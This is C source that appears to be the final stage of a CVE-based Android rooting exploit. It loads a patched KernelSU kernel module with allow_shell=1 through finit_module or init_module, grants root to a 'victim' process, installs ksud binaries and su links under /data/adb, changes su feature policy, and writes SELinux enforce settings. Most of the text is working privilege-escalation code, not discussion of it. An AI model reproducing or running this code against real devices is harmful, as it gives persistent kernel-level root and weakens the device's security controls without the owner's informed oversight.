static int write_stage_marker(const char *marker)
{
    char out[256], cmd[1200];

    if (!marker || !marker[0])
        return -1;
    snprintf(cmd, sizeof(cmd),
             "printf 'v=1\\nflavor=%s\\nmanager=%s\\nappid=%d\\nsha256=%s\\n' > '%s'",
             g_flavor[0] ? g_flavor : "unknown",
             g_manager_pkg[0] ? g_manager_pkg : "unknown",
             g_manager_appid, g_module_sha, marker);
    if (stage_cmd(cmd, out, sizeof(out), 8000) != 0) {
        printf("[ksu] warning: cannot write stage marker %s\n", marker);
        elog("stage marker write failed");
        return -1;
    }
    return 0;
}

static int marker_read_field(const char *buf, const char *key, char *out,
                             size_t cap)
{
    size_t klen = strlen(key);
    const char *p = buf;

    while (p && *p) {
        const char *eol = strchr(p, '\n');
        size_t len = eol ? (size_t)(eol - p) : strlen(p);

        if (len > klen && !strncmp(p, key, klen) && p[klen] == '=') {
            size_t vlen = len - klen - 1;

            if (vlen >= cap)
                vlen = cap - 1;
            memcpy(out, p + klen + 1, vlen);
            out[vlen] = 0;
            if (vlen && out[vlen - 1] == '\r')
                out[vlen - 1] = 0;
            return 0;
        }
        if (!eol)
            break;
        p = eol + 1;
    }
    return -1;
}

/* 0 = live marker matches current selection, 1 = marker absent,
 * 2 = marker present but empty/legacy, 3 = valid marker for something else. */
static int marker_state(const char *marker)
{
    FILE *f;
    char buf[512], fl[32], mgr[128], aid[32], sha[80];
    size_t n;

    if (!marker || access(marker, F_OK) != 0)
        return 1;
    f = fopen(marker, "r");
    if (!f)
        return 2;
    n = fread(buf, 1, sizeof(buf) - 1, f);
    fclose(f);
    buf[n] = 0;
    if (n == 0)
        return 2;
    if (marker_read_field(buf, "flavor", fl, sizeof(fl)) != 0 ||
        marker_read_field(buf, "manager", mgr, sizeof(mgr)) != 0 ||
        marker_read_field(buf, "appid", aid, sizeof(aid)) != 0 ||
        marker_read_field(buf, "sha256", sha, sizeof(sha)) != 0)
        return 2;
    if (strcmp(fl, g_flavor) == 0 &&
        strcmp(mgr, g_manager_pkg) == 0 &&
        atoi(aid) == g_manager_appid &&
        strcmp(sha, g_module_sha) == 0)
        return 0;
    return 3;
}

/* Put the user's saved feature config back if stage_install replaced it. */
static int restore_feature_snapshot(void)
{
    char out[512];

    return stage_cmd("if [ -f /data/adb/ksu/.feature_config.1root.bak ]; then "
                     "cp -f /data/adb/ksu/.feature_config.1root.bak /data/adb/ksu/.feature_config && "
                     "rm -f /data/adb/ksu/.feature_config.1root.bak || exit 1; "
                     "/data/adb/ksud feature load >/dev/null 2>&1 || exit 2; fi",
                     out, sizeof(out), 8000);
}

/* Success path: restore the saved shell policy for next boot and leave
 * shell su open in runtime for this app-launched boot. */
static int finalize_feature_config(void)
{
    char out[512];
    int rc = restore_feature_snapshot();

    if (rc != 0)
        printf("[ksu] feature snapshot restore rc=%d; keeping current feature state\n", rc);
    return stage_cmd("/data/adb/ksud feature set shell_su_adb_only 0 >/dev/null 2>&1; "
                     "/data/adb/ksud feature save >/dev/null 2>&1",
                     out, sizeof(out), 8000);
}

static int stage_install(void)
{
    char out[2048], cmd[1200], marker[128];
    int have_marker = stage_marker(marker, sizeof(marker)) == 0;
    int rc;

    if (have_marker && access(marker, F_OK) == 0) {
        printf("[ksu] stage already applied this boot; skipping duplicate setup\n");
        elog("stage already applied this boot; skipping duplicate setup");
        return 0;
    }
    ensure_ksud_path();
    snprintf(cmd, sizeof(cmd),
             "mkdir -p /data/adb/ksu/bin /data/adb/modules && "
             "chmod 755 %s && cp -f %s /data/adb/ksud.new && "
             "chmod 755 /data/adb/ksud.new && mv -f /data/adb/ksud.new /data/adb/ksud",
             g_ksud, g_ksud);
    rc = stage_cmd(cmd, out, sizeof(out), 15000);
    printf("[ksu] stage cp rc=%d: %s\n", rc, out);
    if (rc != 0)
        return -1;
    /* Run "install" from the staged source path, not /data/adb/ksud.
     * KernelSU-Next's ksud removes /data/adb/ksud first and then copies
     * std::env::current_exe(), which resolves to the deleted file and
     * fails with ENOENT (os error 2) when started as /data/adb/ksud. */
    snprintf(cmd, sizeof(cmd), "%s install", g_ksud);
    rc = stage_cmd(cmd, out, sizeof(out), 30000);
    printf("[ksu] ksud install rc=%d: %s\n", rc, out);
    if (rc != 0)
        return -1;
    (void)stage_cmd("ln -sf /data/adb/ksud /data/adb/ksu/bin/su && "
                    "ln -sf /data/adb/ksud /data/adb/ksu/bin/ksud",
                    out, sizeof(out), 10000);

    /* The kernel module is already live, so late-load skips loading its own
     * (possibly mismatched) ko and instead runs the full late-load userspace
     * path. That path installs ksud assets, applies stage scripts, and
     * reapplies the saved feature config. Back up the user's config once and
     * keep shell su usable for this app-launched session. */
    /* shell_su_adb_only is a OneSU Manager feature key; other managers' ksud
     * rejects it. Apply it best-effort and keep going (only OneSU Manager
     * kernels have that gate; su already works via allow_shell=1). */
    rc = stage_cmd("if [ ! -f /data/adb/ksu/.feature_config.1root.bak ] && "
                   "[ -f /data/adb/ksu/.feature_config ]; then "
                   "cp -f /data/adb/ksu/.feature_config /data/adb/ksu/.feature_config.1root.bak; fi; "
                   "/data/adb/ksud feature set shell_su_adb_only 0 >/dev/null 2>&1; "
                   "/data/adb/ksud feature save >/dev/null 2>&1; exit 0",
                   out, sizeof(out), 15000);
    printf("[ksu] temporary feature policy rc=%d (shell_su_adb_only best-effort)\n", rc);
    int late_ok = 0;
    if (g_manager_pkg[0]) {
        int before = manager_pid();

        /* Run late-load from the staged source path, not /data/adb/ksud:
         * KernelSU-Next's late_load calls utils::install(None), which removes
         * /data/adb/ksud and then copies current_exe().  Invoked as
         * /data/adb/ksud that copy fails with ENOENT after the remove; ksud
         * is gone and the manager restart never runs.  From the source path
         * current_exe() still exists and install restores /data/adb/ksud. */
        snprintf(cmd, sizeof(cmd),
                 "%s late-load --allow-shell --package-name '%s'",
                 g_ksud, g_manager_pkg);
        rc = stage_cmd(cmd, out, sizeof(out), 45000);
        printf("[ksu] ksud late-load rc=%d: %s\n", rc, out);
        elog("ksud late-load rc=%d before_pid=%d", rc, before);
        late_ok = rc == 0;
        if (late_ok)
            wait_late_load_complete(before);
        else
            elog("late-load failed rc=%d; using fallback stages", rc);
    }

    (void)stage_cmd("/data/adb/ksud feature set su_compat 1; "
                    "/data/adb/ksud feature set sulog 1; "
                    "/data/adb/ksud feature set shell_su_adb_only 0; "
                    "/data/adb/ksud feature set zygisk 1 2>/dev/null; "
                    "/data/adb/ksud feature set zygisk_next 1 2>/dev/null",
                    out, sizeof(out), 10000);
    elog("feature policy applied after late-load");

    /* late-load already runs handle_updated_modules(), the late-load,
     * post-mount, service and boot-completed module stages, feature init,
     * and restarts the manager.  Running post-fs-data/services/boot-completed
     * again (or starting service.sh ourselves) starts module scripts two or
     * three times; on a live Android system that can duplicate daemons or
     * mounts and freeze the device.  Only use the fallback path when
     * late-load itself failed. */
    if (!late_ok) {
        rc = stage_cmd("/data/adb/ksud post-fs-data", out, sizeof(out), 60000);
        printf("[ksu] fallback post-fs-data rc=%d\n", rc);
        rc = stage_cmd("/data/adb/ksud services", out, sizeof(out), 30000);
        printf("[ksu] fallback services rc=%d: %s\n", rc, out);
        rc = stage_cmd("/data/adb/ksud boot-completed", out, sizeof(out), 30000);
        printf("[ksu] fallback boot-completed rc=%d: %s\n", rc, out);
        (void)stage_cmd("/data/adb/ksud module update 2>/dev/null; "
                        "/data/adb/ksud module mount 2>/dev/null; "
                        "/data/adb/ksud metamodule mount 2>/dev/null",
                        out, sizeof(out), 30000);
        (void)stage_cmd("nohup /data/adb/ksud sudaemon >/dev/null 2>&1 &",
                        out, sizeof(out), 10000);
    }
    (void)stage_cmd("/data/adb/ksud debug mark refresh", out, sizeof(out),
                    5000);

    /* late-load restarts the manager itself. Only force-stop here when the
     * fallback path was used so the manager still re-reads fresh state. */
    if (!late_ok && g_manager_pkg[0]) {
        snprintf(cmd, sizeof(cmd), "am force-stop %s", g_manager_pkg);
        (void)stage_cmd(cmd, out, sizeof(out), 10000);
    }
    if (have_marker) {
        (void)write_stage_marker(marker);
        printf("[ksu] stage marker written: flavor=%s manager=%s appid=%d\n",
               g_flavor[0] ? g_flavor : "unknown", g_manager_pkg,
               g_manager_appid);
        elog("stage marker written: flavor=%s manager=%s appid=%d",
             g_flavor[0] ? g_flavor : "unknown", g_manager_pkg,
             g_manager_appid);
    }
    return 0;
}

/* Read the kernel ring buffer through the syslog syscall and keep it next to
 * the payload.  Runs in the capped child right after finit_module(), before
 * su is checked, so a failed module bring-up still leaves its dmesg behind. */
static void ksu_dump_kmsg(const char *tag)
{
    unsigned char *buf;
    long n;
    char dir[512], path[700];
    int f;

    buf = malloc(1 << 20);
    if (!buf)
        return;
    errno = 0;
    n = syscall(116 /* __NR_syslog */, 3 /* READ_ALL */, buf, 1 << 20);
    if (self_dir(dir, sizeof(dir)) != 0)
        snprintf(dir, sizeof(dir), "/data/local/tmp");
    snprintf(path, sizeof(path), "%s/kmsg_%s.txt", dir, tag);
    f = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (f >= 0) {
            if (n > 0) {
            long i;

            for (i = 0; i + 11 <= n; i++) {
                if (!memcmp(buf + i, "128MB range", 11)) {
                    g_bad_dispatch = 1;
                    break;
                }
            }
            (void)write(f, buf, (size_t)n);
        } else {
            char m[128];
            int l = snprintf(m, sizeof(m), "syslog n=%ld errno=%d\n", n, errno);

            (void)write(f, m, (size_t)l);
        }
        close(f);
    }
    free(buf);
}

int ksu_load_module_child(void)
{
    const char *path = getenv("CVE_KSU_PATCHED");
    unsigned char *img = NULL;
    ssize_t n;
    int fd, err;
    long rc;

    if (!path || !*path) {
        printf("[-] CVE_KSU_PATCHED missing\n");
        return -1;
    }
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        printf("[-] open %s failed errno=%d\n", path, errno);
        return -1;
    }
    errno = 0;
    rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
    err = errno;
    close(fd);
    printf("[ksu] finit_module rc=%ld errno=%d\n", rc, err);
    if (rc != 0) {
        struct stat st;
        int f = open(path, O_RDONLY | O_CLOEXEC);

        if (f >= 0 && fstat(f, &st) == 0 && st.st_size > 0) {
            img = malloc((size_t)st.st_size);
            if (img) {
                size_t used = 0;

                while (used < (size_t)st.st_size &&
                       (n = read(f, img + used, (size_t)st.st_size - used)) > 0)
                    used += (size_t)n;
                if (used == (size_t)st.st_size) {
                    errno = 0;
                    rc = syscall(SYS_init_module, img, used,
                                 "allow_shell=1");
                    printf("[ksu] init_module rc=%ld errno=%d\n", rc, errno);
                }
                free(img);
            }
        }
        if (f >= 0)
            close(f);
    }
    if (rc != 0)
        return -1;

    ksu_dump_kmsg("load");

    if (grant_root() == 0 && geteuid() == 0) {
        char out[512], cmd[1200];
        int crc;

        /* Only bootstrap /data/adb/ksud here.  sucompat redirects
         * /system/bin/su to /data/adb/ksud only when that file exists; the
         * parent needs it to get su.  The parent then runs stage_install()
         * once (no duplicate/racing late-load). */
        ensure_ksud_path();
        snprintf(cmd, sizeof(cmd),
                 "mkdir -p /data/adb/ksu/bin /data/adb/modules && "
                 "chmod 755 %s && cp -f %s /data/adb/ksud.new && "
                 "chmod 755 /data/adb/ksud.new && mv -f /data/adb/ksud.new /data/adb/ksud",
                 g_ksud, g_ksud);
        crc = stage_cmd(cmd, out, sizeof(out), 15000);
        printf("[ksu] child bootstrap euid=%s rc=%d: %s\n",
               geteuid() == 0 ? "0" : "nonzero", crc, out);
    } else {
        printf("[ksu] child GRANT_ROOT skipped (uid=%d euid=%d); parent will continue via su/module path\n",
               (int)getuid(), (int)geteuid());
    }
    return 0;
}

/* The child dumps the kernel log right after finit_module(); the parent
 * re-reads that file to learn whether the RKP branch patch failed (module
 * out of +-128MB branch range) instead of waiting 30s on a dead su. */
static int kmsg_bad(void)
{
    char dir[512], path[700];
    unsigned char *buf;
    int f;
    ssize_t n;
    long i;

    if (self_dir(dir, sizeof(dir)) != 0)
        snprintf(dir, sizeof(dir), "/data/local/tmp");
    snprintf(path, sizeof(path), "%s/kmsg_load.txt", dir);
    f = open(path, O_RDONLY | O_CLOEXEC);
    if (f < 0)
        return 0;
    buf = malloc(1 << 20);
    if (!buf) {
        close(f);
        return 0;
    }
    n = read(f, buf, 1 << 20);
    close(f);
    if (n <= 0) {
        free(buf);
        return 0;
    }
    for (i = 0; i + 11 <= n; i++) {
        if (!memcmp(buf + i, "128MB range", 11)) {
            free(buf);
            return 1;
        }
    }
    free(buf);
    return 0;
}

/* --------------------------------------------------------- appid proof */

/* Syscall interface used by the manager to verify the live kernel state.
 * GET_MANAGER_APPID is allowed for root (manager_or_root) on all supported
 * flavors.  SET_MANAGER_APPID through the reboot magic is implemented by
 * KernelSU Next (ksun); other flavors leave the appid unchanged, which the
 * second query detects. */
int s26u_ksu_get_appid(void)
{
    int fd = -1;
    struct { uint32_t appid; } cmd = { 0 };
    long rc;
    int err;

    errno = 0;
    rc = syscall(SYS_reboot, KSU_MAGIC1, KSU_MAGIC2, 0, &fd);
    if (fd < 0) {
        printf("KSU_GET_APPID rc=%ld errno=%d appid=-1\n", rc, errno);
        return 1;
    }
    errno = 0;
    rc = ioctl(fd, 0x80004b0aUL, &cmd); /* KSU_IOCTL_GET_MANAGER_APPID */
    err = errno;
    close(fd);
    printf("KSU_GET_APPID rc=%ld errno=%d appid=%u\n", rc, err, cmd.appid);
    return rc == 0 ? 0 : 1;
}

int s26u_ksu_set_appid(int appid)
{
    unsigned long out = 0;
    long rc;

    errno = 0;
    rc = syscall(SYS_reboot, 0, 10006, (unsigned int)appid, &out);
    printf("KSU_SET_APPID rc=%ld errno=%d appid=%d\n", rc, errno, appid);
    return 0;
}

static int query_manager_appid(int *appid)
{
    char out[512], cmd[1100], *p, *e;
    const char *self = self_exe_path();
    long v;
    int rc;

    if (!self || !*self)
        return -1;
    snprintf(cmd, sizeof(cmd), "%s --ksu-get-appid", self);
    out[0] = 0;
    rc = stage_cmd(cmd, out, sizeof(out), 8000);
    printf("[ksu] manager appid query rc=%d: %s", rc, out);
    elog("manager appid query rc=%d out=%s", rc, out);
    if (rc != 0)
        return -1;
    p = strstr(out, "appid=");
    if (!p)
        return -1;
    p += 6;
    errno = 0;
    v = strtol(p, &e, 10);
    if (e == p || v < 0 || v > 0x7fffffffL)
        return -1;
    *appid = (int)v;
    return 0;
}

static int request_manager_appid_set(int appid)
{
    char out[512], cmd[1100];
    const char *self = self_exe_path();
    int rc;

    if (!self || !*self)
        return -1;
    snprintf(cmd, sizeof(cmd), "%s --ksu-set-appid %d", self, appid);
    out[0] = 0;
    rc = stage_cmd(cmd, out, sizeof(out), 8000);
    printf("[ksu] manager appid update rc=%d: %s", rc, out);
    elog("manager appid update rc=%d out=%s", rc, out);
    return rc;
}

static int ensure_manager_appid(int target)
{
    int cur = -1;

    if (target <= 0) {
        printf("[-] manager appid unavailable\n");
        return -1;
    }
    if (query_manager_appid(&cur) == 0 && cur == target) {
        printf("[ksu] manager appid verified: %d\n", cur);
        return 0;
    }
    printf("[ksu] live kernel manager appid mismatch: current=%d want=%d; trying live update\n",
           cur, target);
    if (request_manager_appid_set(target) == 0) {
        cur = -1;
        if (query_manager_appid(&cur) == 0 && cur == target) {
            printf("[ksu] manager appid updated: %d\n", cur);
            return 0;
        }
    }
    printf("[-] live kernelsu module manager appid is %d, want %d\n", cur, target);
    printf("[-] this kernel module was loaded for another manager/flavor\n");
    printf("[-] REBOOT REQUIRED: restart the phone, then run 99491 again\n");
    return -1;
}

/* --------------------------------------------------------- parent finish */

static int receipt_path_ok(const char *p)
{
    const char *marker;
    const unsigned char *q;

    if (!p || !*p || strlen(p) >= 500)
        return 0;
    if (strncmp(p, "/data/user/0/", 13) != 0 &&
        strncmp(p, "/data/data/", 11) != 0)
        return 0;
    marker = strstr(p, "/files/root.receipt");
    if (!marker || strcmp(marker, "/files/root.receipt") != 0)
        return 0;
    for (q = (const unsigned char *)p; *q; q++) {
        if ((*q >= 'a' && *q <= 'z') || (*q >= 'A' && *q <= 'Z') ||
            (*q >= '0' && *q <= '9') || *q == '.' || *q == '_' ||
            *q == '-' || *q == '/')
            continue;
        return 0;
    }
    return 1;
}

static int pkg_token_ok(const char *p)
{
    const unsigned char *q;

    if (!p || !*p || strlen(p) >= 128)
        return 0;
    for (q = (const unsigned char *)p; *q; q++) {
        if ((*q >= 'a' && *q <= 'z') || (*q >= '0' && *q <= '9') ||
            *q == '.' || *q == '_')
            continue;
        return 0;
    }
    return 1;
}

static void write_app_receipt(void)
{
    const char *path = getenv("CVE_RECEIPT_FILE");
    const char *mgr = (g_manager_pkg[0] && pkg_token_ok(g_manager_pkg))
                          ? g_manager_pkg : "unknown";
    char cmd[1400], out[256];
    int rc;

    if (!receipt_path_ok(path)) {
        elog("receipt path rejected: %s", path ? path : "(null)");
        return;
    }
    if (geteuid() != 0)
        (void)grant_root();
    if (geteuid() == 0) {
        errno = 0;
        int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);

        if (fd >= 0) {
            char body[256];
            int n = snprintf(body, sizeof(body),
                             "result=done\nmanager=%s\nproof=%s\n",
                             mgr, APP_PROOF);
            if (n > 0 && (size_t)n < sizeof(body) &&
                write(fd, body, (size_t)n) == n) {
                (void)fchmod(fd, 0644);
                close(fd);
                printf("[ksu] receipt written\n");
                elog("receipt written path=%s euid=0", path);
                return;
            }
            elog("receipt direct write failed errno=%d", errno);
            close(fd);
        } else {
            elog("receipt open failed errno=%d path=%s", errno, path);
        }
    } else {
        elog("receipt direct write skipped euid=%d", (int)geteuid());
    }
    snprintf(cmd, sizeof(cmd),
             "printf 'result=done\\nmanager=%s\\nproof=%s\\n' > '%s' && chmod 644 '%s'",
             mgr, APP_PROOF, path, path);
    out[0] = 0;
    rc = stage_cmd(cmd, out, sizeof(out), 10000);
    printf("[ksu] receipt write rc=%d\n", rc);
    elog("receipt fallback rc=%d", rc);
}

int ksu_finish(void)
{
    long dl = now_ms() + 20000L;
    char out[512];
    int ok = 0, restore_rc;

    elog_reset();
    elog("ksu_finish start uid=%d euid=%d", (int)getuid(), (int)geteuid());
    while (now_ms() < dl && !module_live())
        usleep(100000);
    if (!module_live()) {
        printf("[-] kernelsu module not live\n");
        elog("module not live after 20s");
        return -1;
    }
    printf("[ksu] module live\n");
    elog("module live");

    /* The victim child runs GRANT_ROOT and stages ksud itself, possibly
     * after the capcheck result reached us.  Give it time to finish before
     * falling back to our own (non-root) creds. */
    dl = now_ms() + 30000L;
    while (now_ms() < dl) {
        if (kmsg_bad()) {
            g_bad_dispatch = 1;
            break;
        }
        out[0] = 0;
        if (su_cmd_timeout("id", out, sizeof(out), 10000) == 0 &&
            strstr(out, "u:r:ksu:s0")) {
            printf("[ksu] su usable: %s\n", out);
            elog("su usable: %s", out);
            g_su_ok = 1;
            break;
        }
        usleep(250000);
    }

    if (g_bad_dispatch) {
        printf("[-] BAD BOOT: KernelSU dispatcher out of the +-128MB branch range\n");
        printf("[-] the module landed too far from kernel text; RKP branch patch failed\n");
        printf("[-] su cannot come up on this boot: REBOOT the phone and run again\n");
        elog("bad boot: dispatcher out of branch range");
        return -1;
    }

    /* Keep cleanup off su: after late-load restarts the manager, a su
     * request can wait on the manager.  su is verified with a bounded probe
     * at the end. */
    if (parent_take_root() == 0) {
        printf("[ksu] parent GRANT_ROOT ok; cleanup runs without su\n");
        elog("parent GRANT_ROOT ok; cleanup runs without su");
    } else if (!g_su_ok) {
        printf("[-] GRANT_ROOT failed and su is not usable\n");
        elog("GRANT_ROOT failed and su is not usable euid=%d", (int)geteuid());
        return -1;
    } else {
        elog("parent GRANT_ROOT failed; cleanup falls back to su");
    }

    /* Always install/configure ksud for this module, even when su already
     * works from an earlier KSU install.  Otherwise the manager stays in
     * "jailbreak mode" with empty Superuser/Modules lists because nothing
     * ever created /data/adb/ksu or registered the manager with ksud. */
    if (stage_install() != 0) {
        printf("[-] stage install failed\n");
        elog("stage install failed");
        (void)restore_feature_snapshot();
        return -1;
    }
    elog("stage install done");

    {
        long su_dl = now_ms() + 12000L;

        while (now_ms() < su_dl && !ok) {
            out[0] = 0;
            if (su_cmd_timeout("id -u", out, sizeof(out), 3000) == 0) {
                char *e;
                long v = strtol(out, &e, 10);

                if (e != out && v == 0)
                    ok = 1;
            }
            if (!ok)
                usleep(250000);
        }
    }
    if (!ok) {
        printf("[-] su root check failed\n");
        elog("final su root check failed");
        (void)restore_feature_snapshot();
        return -1;
    }
    printf("[ksu] su -c id -u = 0\n");
    elog("final su root check ok");
    if (ensure_manager_appid(g_manager_appid) != 0) {
        printf("[-] stage installed but live kernel manager appid mismatch\n");
        elog("manager appid verification failed (want %d)", g_manager_appid);
        (void)restore_feature_snapshot();
        return 42;
    }
    elog("manager appid verified: %d", g_manager_appid);
    (void)stage_cmd("echo 1 > /sys/fs/selinux/enforce", out, sizeof(out),
                    5000);
    printf("[ksu] selinux enforcing restored\n");
    elog("selinux enforcing restored");
    restore_rc = finalize_feature_config();
    printf("[ksu] unknown-app su requests disabled; feature config rc=%d\n", restore_rc);
    elog("feature config restored rc=%d", restore_rc);
    write_app_receipt();
    printf("ROOT DONE\n");
    fflush(stdout);
    return 0;
}

/* Entry point for run_99491.sh when /proc/modules already lists kernelsu.
 * The module cannot be replaced in the same boot (finit_module returns
 * EEXIST), so verify that the live module really belongs to the selected
 * manager before reporting success.  KernelSU Next can update its manager
 * appid at runtime; other flavors require a reboot. */
int s26u_live(void)
{
    char dir[512], modbuf[1024], sha[65], marker[160], out[512];
    const char *module, *e;
    int appid = 0, ms, restore_rc;

    elog_reset();
    elog("s26u_live start uid=%d euid=%d", (int)getuid(), (int)geteuid());
    if (!module_live()) {
        printf("[-] live check: kernelsu module not live\n");
        return 1;
    }
    e = getenv("CVE99491_FLAVOR");
    if (e && *e)
        snprintf(g_flavor, sizeof(g_flavor), "%s", e);
    else
        g_flavor[0] = 0;
    e = getenv("CVE99491_MANAGER");
    if (!e || !*e) e = getenv("CVE_KSU_MANAGER");
    if (e && *e)
        snprintf(g_manager_pkg, sizeof(g_manager_pkg), "%s", e);
    else
        g_manager_pkg[0] = 0;
    e = getenv("CVE_KSU_MANAGER_APPID");
    if (e && *e)
        appid = atoi(e);
    if (!g_manager_pkg[0] || appid <= 0) {
        printf("[-] live check: manager=%s appid=%d invalid\n",
               g_manager_pkg[0] ? g_manager_pkg : "(none)", appid);
        return 1;
    }
    if (self_dir(dir, sizeof(dir)) != 0)
        dir[0] = 0;
    module = pick_file("CVE99491_MODULE", dir, "ksu_module.bin", modbuf,
                       sizeof(modbuf));
    if (!module || sha256_file(module, sha) != 0) {
        printf("[-] live check: cannot hash module %s\n",
               module ? module : "(missing)");
        return 1;
    }
    snprintf(g_module_sha, sizeof(g_module_sha), "%s", sha);
    g_manager_appid = appid;
    printf("[ksu] live flavor=%s manager=%s appid=%d module_sha256=%s\n",
           g_flavor[0] ? g_flavor : "unknown", g_manager_pkg, appid, sha);

    if (!su_root_ready()) {
        printf("[-] kernelsu module is live but su is not usable\n");
        printf("[-] REBOOT REQUIRED: restart the phone, then run 99491 again\n");
        elog("live: su not usable");
        return 42;
    }
    g_su_ok = 1;
    printf("[ksu] su usable on live module\n");
    elog("live: su usable");
    if (parent_take_root() == 0) {
        printf("[ksu] live parent GRANT_ROOT ok; cleanup runs without su\n");
        elog("live parent GRANT_ROOT ok; cleanup runs without su");
    }

    if (ensure_manager_appid(appid) != 0)
        return 42;

    ms = stage_marker(marker, sizeof(marker)) == 0 ? marker_state(marker) : 1;
    if (ms == 0) {
        printf("[ksu] stage already applied this boot for this manager; skipping duplicate setup\n");
    } else if (ms == 1) {
        printf("[ksu] live module matches manager appid; running stage setup\n");
        if (stage_install() != 0) {
            printf("[-] stage install failed\n");
            (void)restore_feature_snapshot();
            return 1;
        }
    } else if (ms == 2) {
        printf("[ksu] live module matches manager appid; refreshing stage marker\n");
        (void)write_stage_marker(marker);
    } else {
        printf("[-] live module was loaded with a different flavor/module this boot\n");
        printf("[-] REBOOT REQUIRED: restart the phone, then run 99491 again\n");
        return 42;
    }

    if (!su_root_ready()) {
        printf("[-] su root check failed\n");
        return 1;
    }
    printf("[ksu] su -c id -u = 0\n");
    if (ms != 1 && g_manager_pkg[0]) {
        char cmd[256];

        snprintf(cmd, sizeof(cmd), "am force-stop '%s'", g_manager_pkg);
        (void)stage_cmd(cmd, out, sizeof(out), 10000);
        printf("[ksu] manager force-stopped so it reloads the live kernel state\n");
    }
    (void)stage_cmd("echo 1 > /sys/fs/selinux/enforce", out, sizeof(out),
                    10000);
    printf("[ksu] selinux enforcing restored\n");
    restore_rc = finalize_feature_config();
    printf("[ksu] unknown-app su requests disabled; feature config rc=%d\n",
           restore_rc);
    elog("live: feature config restored rc=%d", restore_rc);
    write_app_receipt();
    printf("ROOT DONE\n");
    fflush(stdout);
    return 0;
}
